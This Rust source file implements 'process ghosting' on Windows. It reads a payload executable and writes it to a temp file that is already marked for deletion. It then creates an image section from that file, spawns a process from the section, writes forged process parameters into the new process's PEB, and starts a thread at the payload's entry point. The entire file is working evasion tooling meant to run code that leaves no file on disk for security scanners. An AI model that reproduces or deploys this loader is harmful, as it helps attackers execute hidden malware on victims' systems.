#![allow(non_snake_case)]

use std::path::Path;
use std::ptr::null_mut;

use ntapi::ntioapi::{
    FileDispositionInformation, NtOpenFile, NtSetInformationFile, NtWriteFile, IO_STATUS_BLOCK,
    PIO_APC_ROUTINE,
};
use ntapi::ntmmapi::{
    NtAllocateVirtualMemory, NtCreateSection, NtReadVirtualMemory, NtWriteVirtualMemory,
};
use ntapi::ntobapi::NtClose;
use ntapi::ntpebteb::PEB;
use ntapi::ntpsapi::{
    NtCreateProcessEx, NtCreateThreadEx, NtCurrentProcess, NtQueryInformationProcess,
    ProcessBasicInformation, PROCESS_BASIC_INFORMATION,
};
use ntapi::ntrtl::{
    RtlCreateProcessParametersEx, RtlDestroyProcessParameters, RTL_USER_PROCESS_PARAMETERS,
    RTL_USER_PROC_PARAMS_NORMALIZED,
};

use winapi::ctypes::c_void;
use winapi::shared::minwindef::MAX_PATH;
use winapi::shared::ntdef::{
    InitializeObjectAttributes, NTSTATUS, NT_SUCCESS, NULL, OBJECT_ATTRIBUTES, UNICODE_STRING,
};
use winapi::shared::ntstatus::STATUS_SUCCESS;
use winapi::um::errhandlingapi::GetLastError;
use winapi::um::fileapi::{
    CreateFileA, GetFileSize, GetTempFileNameA, GetTempPathA, FILE_DISPOSITION_INFO, OPEN_EXISTING,
};
use winapi::um::handleapi::{CloseHandle, INVALID_HANDLE_VALUE};
use winapi::um::memoryapi::{
    MapViewOfFile, UnmapViewOfFile, VirtualAlloc, VirtualFree, FILE_MAP_READ,
};
use winapi::um::processenv::GetCurrentDirectoryA;
use winapi::um::processthreadsapi::{GetProcessId, GetThreadId};
use winapi::um::userenv::CreateEnvironmentBlock;
use winapi::um::winbase::CreateFileMappingA;
use winapi::um::winnt::{
    DELETE, FILE_ATTRIBUTE_NORMAL, FILE_GENERIC_READ, FILE_GENERIC_WRITE, FILE_SHARE_DELETE,
    FILE_SHARE_READ, FILE_SHARE_WRITE, GENERIC_READ, IMAGE_DOS_HEADER, IMAGE_DOS_SIGNATURE,
    IMAGE_FILE_MACHINE_AMD64, IMAGE_NT_HEADERS32, IMAGE_NT_HEADERS64, IMAGE_NT_SIGNATURE,
    LARGE_INTEGER, MEM_COMMIT, MEM_RELEASE, MEM_RESERVE, PAGE_READONLY, PAGE_READWRITE,
    PROCESS_ALL_ACCESS, SECTION_ALL_ACCESS, SEC_IMAGE, SYNCHRONIZE, THREAD_ALL_ACCESS,
};

use crate::logger::{log_debug, log_ghost, log_info, log_ok, log_step, log_warn};

const PS_INHERIT_HANDLES: u32 = 4;
const OBJ_CASE_INSENSITIVE: u32 = 0x0000_0040;
const MAX_NT_OFFSET: i32 = 1024;
const FILE_SUPERSEDE: u32 = 0x0000_0000;
const FILE_SYNCHRONOUS_IO_NONALERT: u32 = 0x0000_0020;

const PARAM_POINTER_OFFSETS: [usize; 9] = [
    0x40, 0x58, 0x68, 0x78, 0x80, 0xB8, 0xC8, 0xD8, 0xE8,
];

pub fn run_ghost(target_path: &str, payload_path: &str) -> Result<(), String> {
    log_step(1, "Reading payload file");
    let (payload_buffer, payload_size) = read_payload(payload_path)?;
    log_debug(&format!(
        "Payload loaded: {} bytes at {:?}",
        payload_size, payload_buffer
    ));

    let result = ghost_flow(target_path, payload_buffer, payload_size);

    unsafe {
        if !payload_buffer.is_null() {
            let _ = VirtualFree(payload_buffer, 0, MEM_RELEASE);
        }
    }

    result
}

fn ghost_flow(
    target_path: &str,
    payload_buffer: *mut c_void,
    payload_size: u32,
) -> Result<(), String> {
    log_step(2, "Creating temp path");
    let temp_path = create_temp_path()?;
    log_ghost(&format!("Temp path: {}", temp_path));

    log_step(3, "Building ghost section");
    let h_ghost_section = create_ghost_section(&temp_path, payload_buffer, payload_size)?;
    log_debug(&format!("Ghost section: {:?}", h_ghost_section));

    log_step(4, "Spawning ghost process");
    create_ghost_process(target_path, h_ghost_section, payload_buffer)
}

fn read_payload(path: &str) -> Result<(*mut c_void, u32), String> {
    unsafe {
        let file_handle = CreateFileA(
            path.as_ptr() as *const i8,
            GENERIC_READ,
            FILE_SHARE_READ,
            null_mut(),
            OPEN_EXISTING,
            FILE_ATTRIBUTE_NORMAL,
            null_mut(),
        );

        if file_handle == INVALID_HANDLE_VALUE {
            return Err(format!("CreateFileA failed: {}", GetLastError()));
        }

        let map_handle =
            CreateFileMappingA(file_handle, null_mut(), PAGE_READONLY, 0, 0, null_mut());
        if map_handle.is_null() {
            CloseHandle(file_handle);
            return Err(format!("CreateFileMappingA failed: {}", GetLastError()));
        }

        let mapped = MapViewOfFile(map_handle, FILE_MAP_READ, 0, 0, 0);
        if mapped.is_null() {
            CloseHandle(map_handle);
            CloseHandle(file_handle);
            return Err(format!("MapViewOfFile failed: {}", GetLastError()));
        }

        let file_size = GetFileSize(file_handle, null_mut());
        if file_size == u32::MAX || file_size == 0 {
            UnmapViewOfFile(mapped);
            CloseHandle(map_handle);
            CloseHandle(file_handle);
            return Err("Invalid payload size".to_string());
        }

        let raw = VirtualAlloc(
            null_mut(),
            file_size as usize,
            MEM_COMMIT | MEM_RESERVE,
            PAGE_READWRITE,
        );

        if raw.is_null() {
            UnmapViewOfFile(mapped);
            CloseHandle(map_handle);
            CloseHandle(file_handle);
            return Err(format!("VirtualAlloc failed: {}", GetLastError()));
        }

        std::ptr::copy_nonoverlapping(mapped as *const u8, raw as *mut u8, file_size as usize);

        UnmapViewOfFile(mapped);
        CloseHandle(map_handle);
        CloseHandle(file_handle);

        Ok((raw, file_size))
    }
}

fn create_temp_path() -> Result<String, String> {
    let mut sz_tmp_path: [u8; MAX_PATH] = [0; MAX_PATH];
    let mut sz_tmp_file: [u8; MAX_PATH] = [0; MAX_PATH];

    unsafe {
        let status = GetTempPathA(MAX_PATH as u32, sz_tmp_path.as_mut_ptr() as *mut i8);
        if status == 0 {
            return Err(format!("GetTempPathA failed: {}", GetLastError()));
        }

        let status = GetTempFileNameA(
            sz_tmp_path.as_ptr() as *const i8,
            b"SP\0".as_ptr() as *const i8,
            0,
            sz_tmp_file.as_mut_ptr() as *mut i8,
        );

        if status == 0 {
            return Err(format!("GetTempFileNameA failed: {}", GetLastError()));
        }
    }

    let len = sz_tmp_file
        .iter()
        .position(|&c| c == 0)
        .unwrap_or(sz_tmp_file.len());
    String::from_utf8(sz_tmp_file[..len].to_vec()).map_err(|e| format!("Temp path UTF-8 error: {}", e))
}

fn rtl_init_unicode_string(us_struct: *mut UNICODE_STRING, buffer: *const u16) {
    unsafe {
        if !buffer.is_null() {
            let mut length: usize = 0;
            let mut ptr = buffer;
            while *ptr != 0 {
                length += 1;
                ptr = ptr.offset(1);
            }
            length *= 2;
            if length > 0xfffc {
                length = 0xfffc;
            }
            (*us_struct).Buffer = buffer as *mut u16;
            (*us_struct).Length = length as u16;
            (*us_struct).MaximumLength = (length + 2) as u16;
        } else {
            (*us_struct).Buffer = std::ptr::null_mut();
            (*us_struct).Length = 0;
            (*us_struct).MaximumLength = 0;
        }
    }
}

fn create_ghost_section(
    path: &str,
    payload: *mut c_void,
    size: u32,
) -> Result<*mut c_void, String> {
    let mut wide: Vec<u16> = format!("\\??\\{}", path).encode_utf16().collect();
    wide.push(0);

    unsafe {
        let mut us_path: UNICODE_STRING = std::mem::zeroed();
        rtl_init_unicode_string(&mut us_path, wide.as_ptr());

        let mut attr: OBJECT_ATTRIBUTES = std::mem::zeroed();
        InitializeObjectAttributes(&mut attr, &mut us_path, OBJ_CASE_INSENSITIVE, NULL, NULL);

        let mut status_block: IO_STATUS_BLOCK = std::mem::zeroed();
        let mut file_handle: *mut c_void = INVALID_HANDLE_VALUE;

        let mut disposition: FILE_DISPOSITION_INFO = std::mem::zeroed();
        disposition.DeleteFile = 1;

        let status = NtOpenFile(
            &mut file_handle,
            DELETE | SYNCHRONIZE | FILE_GENERIC_WRITE | FILE_GENERIC_READ,
            &mut attr,
            &mut status_block,
            FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
            FILE_SUPERSEDE | FILE_SYNCHRONOUS_IO_NONALERT,
        );

        if !NT_SUCCESS(status) {
            return Err(format!("NtOpenFile failed: {:#X}", status));
        }

        let status = NtSetInformationFile(
            file_handle,
            &mut status_block,
            &mut disposition as *const _ as *mut _,
            std::mem::size_of::<FILE_DISPOSITION_INFO>() as u32,
            FileDispositionInformation,
        );

        if !NT_SUCCESS(status) {
            let _ = NtClose(file_handle);
            return Err(format!("NtSetInformationFile failed: {:#X}", status));
        }

        let mut li: LARGE_INTEGER = std::mem::zeroed();
        let status = NtWriteFile(
            file_handle,
            NULL,
            std::mem::zeroed::<PIO_APC_ROUTINE>(),
            NULL,
            &mut status_block,
            payload,
            size,
            &mut li,
            null_mut(),
        );

        if !NT_SUCCESS(status) {
            let _ = NtClose(file_handle);
            return Err(format!("NtWriteFile failed: {:#X}", status));
        }

        let mut section_handle: *mut c_void = INVALID_HANDLE_VALUE;
        let status = NtCreateSection(
            &mut section_handle,
            SECTION_ALL_ACCESS,
            null_mut(),
            null_mut(),
            PAGE_READONLY,
            SEC_IMAGE,
            file_handle,
        );

        let _ = NtClose(file_handle);

        if !NT_SUCCESS(status) {
            return Err(format!("NtCreateSection failed: {:#X}", status));
        }

        Ok(section_handle)
    }
}

unsafe fn get_current_directory() -> String {
    let mut buf: [u8; MAX_PATH] = [0; MAX_PATH];
    GetCurrentDirectoryA(MAX_PATH as u32, buf.as_mut_ptr().cast());
    let len = buf.iter().position(|&c| c == 0).unwrap_or(buf.len());
    String::from_utf8_lossy(&buf[..len]).to_string()
}

unsafe fn get_directory(path: &str) -> Option<&str> {
    let path = Path::new(path);
    match path.parent() {
        Some(parent) if parent.exists() => parent.to_str(),
        _ => None,
    }
}

fn patch_block_pointer(
    block: &mut [u8],
    offset: usize,
    local_base: usize,
    total: usize,
    delta: isize,
) {
    if offset + std::mem::size_of::<usize>() > block.len() {
        return;
    }
    let slot = unsafe { block.as_mut_ptr().add(offset) as *mut usize };
    let value = unsafe { std::ptr::read_unaligned(slot) };
    if value == 0 {
        return;
    }
    if value < local_base || value >= local_base + total {
        return;
    }
    let shifted = (value as isize).wrapping_add(delta) as usize;
    unsafe {
        std::ptr::write_unaligned(slot, shifted);
    }
}

fn initialize_process_parms(
    h_process: *mut c_void,
    target_process: &str,
    pp_image_base: &mut *mut c_void,
) -> Result<(), String> {
    unsafe {
        let mut status: NTSTATUS = STATUS_SUCCESS;
        let mut us_command_line: UNICODE_STRING = std::mem::zeroed();
        let mut us_nt_image_path: UNICODE_STRING = std::mem::zeroed();
        let mut us_current_directory: UNICODE_STRING = std::mem::zeroed();
        let mut p_user_proc_parms: *mut RTL_USER_PROCESS_PARAMETERS = null_mut();
        let mut p_environment: *mut c_void = null_mut();

        let mut wide_target_path: Vec<u16> = target_process.encode_utf16().collect();
        wide_target_path.push(0);

        let cur_dir = get_current_directory();
        let target_dir = get_directory(target_process).unwrap_or(cur_dir.as_str());
        let mut wide_target_dir: Vec<u16> = target_dir.encode_utf16().collect();
        wide_target_dir.push(0);

        if CreateEnvironmentBlock(&mut p_environment, null_mut(), 1) == 0 {
            return Err(format!("CreateEnvironmentBlock failed: {}", GetLastError()));
        }

        let mut proc_info: PROCESS_BASIC_INFORMATION = std::mem::zeroed();
        status = NtQueryInformationProcess(
            h_process,
            ProcessBasicInformation,
            &mut proc_info as *mut _ as *mut _,
            std::mem::size_of::<PROCESS_BASIC_INFORMATION>() as u32,
            null_mut(),
        );

        if !NT_SUCCESS(status) {
            return Err(format!("NtQueryInformationProcess failed: {:#X}", status));
        }

        log_debug(&format!("Ghost PEB: {:?}", proc_info.PebBaseAddress));

        rtl_init_unicode_string(&mut us_command_line, wide_target_path.as_ptr());
        rtl_init_unicode_string(&mut us_current_directory, wide_target_dir.as_ptr());
        rtl_init_unicode_string(&mut us_nt_image_path, wide_target_path.as_ptr());

        status = RtlCreateProcessParametersEx(
            &mut p_user_proc_parms,
            &mut us_nt_image_path,
            null_mut(),
            &mut us_current_directory,
            &mut us_command_line,
            p_environment,
            null_mut(),
            null_mut(),
            null_mut(),
            null_mut(),
            RTL_USER_PROC_PARAMS_NORMALIZED,
        );

        if !NT_SUCCESS(status) {
            return Err(format!("RtlCreateProcessParametersEx failed: {:#X}", status));
        }

        let mut peb: PEB = std::mem::zeroed();
        status = NtReadVirtualMemory(
            h_process,
            proc_info.PebBaseAddress as *mut _,
            &mut peb as *mut _ as *mut _,
            std::mem::size_of::<PEB>(),
            null_mut(),
        );

        if !NT_SUCCESS(status) {
            let _ = RtlDestroyProcessParameters(p_user_proc_parms);
            return Err(format!("NtReadVirtualMemory failed: {:#X}", status));
        }

        *pp_image_base = peb.ImageBaseAddress;
        log_debug(&format!("Ghost ImageBase: {:?}", peb.ImageBaseAddress));

        let local_base = p_user_proc_parms as usize;
        let mut total = (*p_user_proc_parms).Length as usize;
        if !(*p_user_proc_parms).Environment.is_null() {
            let env_end = (*p_user_proc_parms).Environment as usize
                + (*p_user_proc_parms).EnvironmentSize as usize;
            if env_end > local_base + total {
                total = env_end - local_base;
            }
        }
        if total == 0 {
            let _ = RtlDestroyProcessParameters(p_user_proc_parms);
            return Err("Process parameters block is empty".to_string());
        }

        let mut block = std::slice::from_raw_parts(local_base as *const u8, total).to_vec();

        let mut remote_base: *mut c_void = local_base as *mut c_void;
        let mut remote_size = total;

        status = NtAllocateVirtualMemory(
            h_process,
            &mut remote_base,
            0,
            &mut remote_size,
            MEM_COMMIT | MEM_RESERVE,
            PAGE_READWRITE,
        );

        if !NT_SUCCESS(status) {
            let _ = RtlDestroyProcessParameters(p_user_proc_parms);
            return Err(format!("NtAllocateVirtualMemory failed: {:#X}", status));
        }

        let delta = remote_base as isize - local_base as isize;
        if delta != 0 {
            log_warn(&format!(
                "Remote allocation relocated by {:#X}; relocating internal pointers",
                delta
            ));
            for offset in PARAM_POINTER_OFFSETS {
                patch_block_pointer(&mut block, offset, local_base, total, delta);
            }
        }

        let mut written: usize = 0;
        status = NtWriteVirtualMemory(
            h_process,
            remote_base,
            block.as_ptr() as *mut c_void,
            block.len(),
            &mut written,
        );

        if !NT_SUCCESS(status) {
            let _ = RtlDestroyProcessParameters(p_user_proc_parms);
            return Err(format!("NtWriteVirtualMemory[1] failed: {:#X}", status));
        }

        let peb_base = proc_info.PebBaseAddress as *mut u8;
        let params_field_offset =
            (&peb.ProcessParameters as *const _ as usize) - (&peb as *const _ as usize);
        let remote_params_slot = peb_base.add(params_field_offset) as *mut c_void;
        let mut remote_params_value = remote_base;

        status = NtWriteVirtualMemory(
            h_process,
            remote_params_slot,
            &mut remote_params_value as *mut _ as *mut c_void,
            std::mem::size_of::<*mut c_void>(),
            &mut written,
        );

        let _ = RtlDestroyProcessParameters(p_user_proc_parms);

        if !NT_SUCCESS(status) {
            return Err(format!("NtWriteVirtualMemory[2] failed: {:#X}", status));
        }

        log_info(&format!(
            "ProcessParameters relocated to {:#X}",
            remote_base as usize
        ));

        Ok(())
    }
}

unsafe fn get_nt_hdr(pe_buffer: *mut c_void) -> *mut c_void {
    if pe_buffer == NULL {
        return NULL;
    }
    let dos = pe_buffer as *const IMAGE_DOS_HEADER;
    if (*dos).e_magic != IMAGE_DOS_SIGNATURE {
        return NULL;
    }
    let nt_offset = (*dos).e_lfanew;
    if nt_offset > MAX_NT_OFFSET {
        return NULL;
    }
    let nt = (pe_buffer as usize + nt_offset as usize) as *const IMAGE_NT_HEADERS32;
    if (*nt).Signature != IMAGE_NT_SIGNATURE {
        return NULL;
    }
    nt as *mut c_void
}

unsafe fn get_arch(pe_buffer: *mut c_void) -> u16 {
    let nt = get_nt_hdr(pe_buffer);
    if nt == NULL {
        return 0;
    }
    (*(nt as *const IMAGE_NT_HEADERS32)).FileHeader.Machine
}

unsafe fn fetch_entry_rva(pe_buffer: *mut c_void) -> Option<u32> {
    let nt = get_nt_hdr(pe_buffer);
    if nt == NULL {
        return None;
    }
    match get_arch(pe_buffer) {
        IMAGE_FILE_MACHINE_AMD64 => {
            let h = nt as *const IMAGE_NT_HEADERS64;
            Some((*h).OptionalHeader.AddressOfEntryPoint)
        }
        _ => {
            let h = nt as *const IMAGE_NT_HEADERS32;
            Some((*h).OptionalHeader.AddressOfEntryPoint)
        }
    }
}

fn create_ghost_process(
    target_process: &str,
    h_ghost_section: *mut c_void,
    payload_buffer: *mut c_void,
) -> Result<(), String> {
    if target_process.is_empty() || h_ghost_section.is_null() || payload_buffer.is_null() {
        return Err("Invalid arguments for create_ghost_process".to_string());
    }

    let mut h_process: *mut c_void = null_mut();
    let mut h_thread: *mut c_void = null_mut();
    let mut image_base: *mut c_void = null_mut();

    unsafe {
        let status = NtCreateProcessEx(
            &mut h_process,
            PROCESS_ALL_ACCESS,
            null_mut(),
            NtCurrentProcess,
            PS_INHERIT_HANDLES,
            h_ghost_section,
            null_mut(),
            null_mut(),
            0,
        );

        let _ = NtClose(h_ghost_section);

        if !NT_SUCCESS(status) {
            return Err(format!("NtCreateProcessEx failed: {:#X}", status));
        }

        log_ok(&format!("Ghost PID: {}", GetProcessId(h_process)));

        if let Err(e) = initialize_process_parms(h_process, target_process, &mut image_base) {
            let _ = NtClose(h_process);
            return Err(e);
        }

        log_debug(&format!("Image base: {:?}", image_base));

        let entry_rva = match fetch_entry_rva(payload_buffer) {
            Some(rva) => rva,
            None => {
                let _ = NtClose(h_process);
                return Err("Failed to parse entry point".to_string());
            }
        };

        let entry_point = (image_base as usize + entry_rva as usize) as *mut c_void;
        log_ghost(&format!("OEP: {:?}", entry_point));

        let status = NtCreateThreadEx(
            &mut h_thread,
            THREAD_ALL_ACCESS,
            null_mut(),
            h_process,
            entry_point,
            null_mut(),
            0,
            0,
            0,
            0,
            null_mut(),
        );

        if !NT_SUCCESS(status) {
            let _ = NtClose(h_process);
            return Err(format!("NtCreateThreadEx failed: {:#X}", status));
        }

        log_ok(&format!("Payload executed. TID: {}", GetThreadId(h_thread)));

        let _ = NtClose(h_thread);
        let _ = NtClose(h_process);
    }

    Ok(())
}